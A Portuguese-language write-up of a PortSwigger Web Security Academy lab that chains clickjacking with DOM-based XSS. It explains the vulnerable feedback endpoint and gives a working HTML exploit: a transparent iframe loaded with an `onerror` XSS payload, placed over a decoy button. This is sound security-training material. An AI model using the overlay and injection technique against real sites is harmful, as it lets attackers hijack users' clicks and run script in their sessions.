# Lab 04 — Exploiting Clickjacking Vulnerability to Trigger DOM-based XSS

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/clickjacking/lab-exploiting-to-trigger-dom-based-xss
**Categoria:** Clickjacking

## Objetivo

Combinar clickjacking com DOM XSS para executar `print()` no contexto da vítima.

## Vulnerabilidade

A aplicação tem uma funcionalidade de feedback em `/feedback` que é vulnerável a DOM XSS. O campo `name` é injetado no DOM sem sanitização. Ao combinar o payload XSS na URL do iframe com clickjacking, o clique da vítima submete o formulário com o payload malicioso, executando código arbitrário.

## Passos para resolver

1. Identificar endpoint de feedback vulnerável a DOM XSS no parâmetro `name`
2. Confirmar XSS visitando URL com payload diretamente: `/feedback?name=<img src=1 onerror=print()>`
3. Montar iframe com payload XSS + calibrar posição do decoy sobre botão "Submit feedback"
4. Entregar à vítima — o clique submete o formulário e executa o XSS

## Exploit / Payload

```html
<style>
  iframe {
    position: relative;
    width: 700px;
    height: 750px;
    opacity: 0.0001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 610px;        /* ajustar para coincidir com botão "Submit feedback" */
    left: 80px;
    z-index: 1;
    font-size: 24px;
    font-weight: bold;
    color: red;
  }
</style>
<div>Click me</div>
<!--
  URL do iframe inclui:
  - name: payload XSS que executa print()
  - email, subject, message: valores válidos para passar validação do formulário
-->
<iframe src="https://SEU-LAB-ID.web-security-academy.net/feedback?name=<img src=1 onerror=print()>&email=x@x.com&subject=x&message=x">
</iframe>
```

## Por que funciona

Este ataque encadeia duas vulnerabilidades. O DOM XSS existe porque o endpoint `/feedback` usa parâmetros GET para pré-preencher os campos do formulário, e o campo `name` é inserido no DOM via `innerHTML` sem sanitização. O clickjacking é necessário porque simplesmente visitar a URL do XSS já executaria o payload — mas neste caso o XSS só dispara quando o formulário é submetido. O iframe carrega a página de feedback com o payload XSS já preenchido no campo `name`, e o clique capturado pela técnica de clickjacking submete o formulário, disparando o `onerror` que executa `print()`.
